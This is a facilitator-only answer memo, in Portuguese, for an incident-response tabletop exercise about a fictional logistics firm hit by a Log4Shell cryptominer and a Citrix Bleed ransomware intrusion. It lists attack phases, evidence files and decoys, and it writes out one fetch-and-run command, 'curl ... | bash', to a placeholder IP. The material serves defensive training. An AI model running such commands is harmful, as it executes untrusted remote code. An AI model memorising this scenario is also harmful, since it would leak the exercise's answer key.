---
id: d5-historia-completa
day: 5
type: memo
source: Facilitador
title: HISTÓRIA COMPLETA: ataque, evidências, ruído e dia da descoberta (só facilitador)
tag: adminonly
adminOnly: true
---
# História completa do exercício (só facilitador)

**Não compartilhe com os jogadores.** Este documento reúne o ataque inteiro, as evidências de cada fase, o que é ruído e em que dia cada coisa pode ser descoberta.

## 1. Resumo em um parágrafo

A Atlântica Logística (850 funcionários, 612 servidores e estações) está em semana de pico. Dois atores atuam ao mesmo tempo, sem ligação entre si. O **Ator A** é um minerador oportunista que entrou pelo Jenkins via Log4Shell em 29/10 e deixou a CPU em 100%: barulhento, simples e fácil de resolver. O **Ator B** é um afiliado de ransomware que sequestrou a sessão VPN de um analista de Logística (Citrix Bleed, CVE-2023-4966), entrou de madrugada, roubou credenciais, tirou 48 GB de dados, destruiu os backups e deixou uma GPO programada para criptografar tudo em **07/11 às 03:00**. O exercício testa se a equipe para no minerador (alerta mais alto) ou segue o fio mais fraco até o ransomware.

## 2. Os personagens

- **jsilva:** João Silva, analista de Logística; de folga em 03/11, trabalha na estação wks-log-0188 e nunca acessa a de colegas. Tem a conta usada no acesso inicial.
- **rsouza:** usuária legítima da estação wks-log-0231 (o pivô); não usa a estação à noite.
- **adm.rcosta:** administrador de domínio (Ricardo Costa), embarcado na noite de 04/11 sem acesso à rede até 07/11. Suas credenciais foram roubadas.
- **svc_backup:** conta de serviço do Veeam, vulnerável a Kerberoasting.
- **MSP (QRadar):** monitora o SOC no horário comercial e tem regras de supressão automática.
- **CISO e diretoria:** pressionam por "nenhuma parada".

## 3. Ator A: o minerador (distração)

- **29/10 09:12:** Log4Shell (CVE-2021-44228) no `jenkins-ci01` a partir de 192.0.2.60.
- **29/10 09:14:** `java` abre `/bin/sh`, que executa `curl http://192.0.2.88:8080/x.sh | bash`.
- **29/10 09:16:** persistência por crontab (`*/10 * * * *` em `/var/tmp/.cache/kworker.sh`).
- **29/10 a 03/11:** CPU 100%, conexão ao pool de mineração (porta 3333).
- **03/11 13:52:** chamado do NOC por CPU. **13:58:** detecção High do Falcon.
- Impacto: baixo (sem movimentação lateral, sem dados). Pode ser resolvido no Dia 1.

**Onde ver:** `d1-falcon-detections`, `d1-fw-network`, `d1-tomcat-access`, `d1-news-log4shell`; extras `d1-shot-jenkins-cpu` e `d1-shot-jenkins-tree`.

## 4. Ator B: o ransomware, fase a fase

| Fase | Quando | O que o atacante faz | Onde está a evidência |
|---|---|---|---|
| 1. Acesso inicial | 02/11 23:41 a 03/11 02:14 | Explora o NetScaler (CVE-2023-4966), rouba o token da sessão 18423 (jsilva) e a reutiliza **sem LOGIN**, a partir de 198.51.100.77 (NL) | `d2-netscaler`, `d2-shot-splunk-vpn`, `d2-shot-ns-sessions` |
| 2. Pivô | 03/11 02:19 | RDP em `wks-log-0231`, vindo do pool VPN, máquina `DESKTOP-9QX2T1L` | `d2-wineventlog` |
| 3. Reconhecimento | 03/11 02:23 a 02:50 | whoami, nltest, net group, AdFind (como ntupd.exe) e SharpHound (como svchelper.exe) | `d2-falcon-processtree`, `d2-falcon-json`, `d1-falcon-detections` (Low) |
| 4. Persistência | 04/11 01:33 e 01:50 | Reusa a sessão e instala AnyDesk como serviço (C2 auxiliar 192.0.2.45) | `d2-anydesk-politica`, `d2-shot-anydesk` |
| 5. Credenciais | 05/11 02:30 a 03:41 | Dump do LSASS (comsvcs.dll), Kerberoasting (9 tickets RC4 em 9 s), pass-the-hash como adm.rcosta no `dc01`, NTDS.dit | `d3-kerberos`, `d3-falcon-detections`, `d3-shot-falcon-tree`, `d3-shot-ad-logons` |
| 6. Exfiltração | 05/11 22:10 a 06/11 00:50 | ~48 GB do `fs01` com rclone renomeado (`svcsync.exe`) para 198.51.100.200 | `d3-egress`, `d3-shot-splunk-egress` |
| 7. Destruição de recuperação | 06/11 01:25 a 02:20 | Veeam (porta 9401, CVE-2023-27532), apaga jobs, repositório e restore points, shadow copies, tenta parar o EDR | `d4-veeam`, `d4-falcon-destruct`, `d4-shot-veeam` |
| 8. Preparação da detonação | 06/11 02:38 a 02:48 | GPO "Windows Update Policy" no domínio, `upd.exe` no SYSVOL, tarefa para **07/11 03:00** | `d4-gpo`, `d4-shot-gpo`, `d4-shot-falcon-host` |
| 9. Detonação | 07/11 03:00 | `upd.exe --all --silent` em 612 hosts | desfecho (Dia 5) |

## 5. Ruído (não é o ataque)

- **Nessus** (`svc_nessus`, 10.20.9.5): scan de madrugada, gera port scan, falhas de logon e detecção de credencial no Falcon (falso positivo).
- **Pentest autorizado** (`d3-pentest`, `d3-pentest-fw`): tráfego e logons de origem externa documentados em contrato.
- **SCCM / PowerShell** (`d3-sccm-powershell`): scripts administrativos legítimos.
- **Brute force de RDP** (`d2-rdp-bruteforce`): internet aberta, sem sucesso, sem relação.
- **Phishing** (`d2-phish`, `d2-shot-mail`): campanha bloqueada quase toda, sem ligação com o pivô.
- **Kaseya (retrospectiva)** (`d3-news-kaseya`): notícia antiga sobre MSP; só contexto.
- **RH / desligamento** (`d3-rh-desligamento`): pessoa desligada, sem relação.
- **uTorrent** em `wks-fin-0112`: PUP inofensivo (Info).
- **IOC 192.0.2.250** citado em redes sociais: falso positivo.
- **Backup legítimo** para 203.0.113.150: aparece ao lado da exfiltração real; a diferença é o destino nunca visto.

## 6. Em que dia dá para descobrir o quê

- **Dia 1:** o minerador completo. Sinais fracos do Ator B: offense 1023 fechada por regra, whoami/nltest Low em `wks-log-0231`. **Dá para desconfiar, não para provar.**
- **Dia 2:** o acesso inicial inteiro (sessão sem LOGIN, RDP de madrugada, AnyDesk, DESKTOP-9QX2T1L). **É o dia em que dá para descobrir o Ator B por completo**, e a janela ideal de contenção.
- **Dia 3:** credenciais roubadas, admin comprometido e a exfiltração de 48 GB. Dá para reconstruir toda a cadeia até aqui.
- **Dia 4:** backups destruídos, GPO e horário da detonação. **Última chance de impedir a criptografia.**
- **Dia 5:** desfecho. Depende do caminho de cada equipe.

**Descobrir tudo** é possível já no fim do Dia 2 (o que e como), no Dia 3 (impacto) e no Dia 4 (prazo). Equipes que ligam os pontos cedo sabem o fim da história antes que ela aconteça.

## 7. Dicas de condução

- Nunca diga que há "dois atacantes". Se perguntarem, devolva: "o que os logs mostram?".
- Ligue o painel **Ao vivo** e observe quem abriu o minerador e quem abriu a VPN.
- Envie a dica do dia só depois do tempo indicado no Roteiro.
- Use os prints extras como resposta a pedidos específicos (veja a lista abaixo).

## 8. Prints sob pedido (extras)

Libere em **Pedidos** quando a equipe pedir o assunto correspondente (use o botão de liberar documento):

- **"CPU do Jenkins / monitoramento"** → `d1-shot-jenkins-cpu`
- **"Processos do Jenkins / quem executou o curl"** → `d1-shot-jenkins-tree`
- **"Detalhe da offense de VPN / por que foi fechada"** → `d2-shot-qradar-1023`
- **"Sessões do NetScaler / de onde veio a sessão"** → `d2-shot-ns-sessions`
- **"Software instalado na estação / AnyDesk"** → `d2-shot-anydesk`
- **"E-mails / phishing"** (ruído) → `d2-shot-mail`
- **"Logons do administrador no DC"** → `d3-shot-ad-logons`
- **"Console do Veeam"** → `d4-shot-veeam`
- **"Detalhe da GPO"** → `d4-shot-gpo`
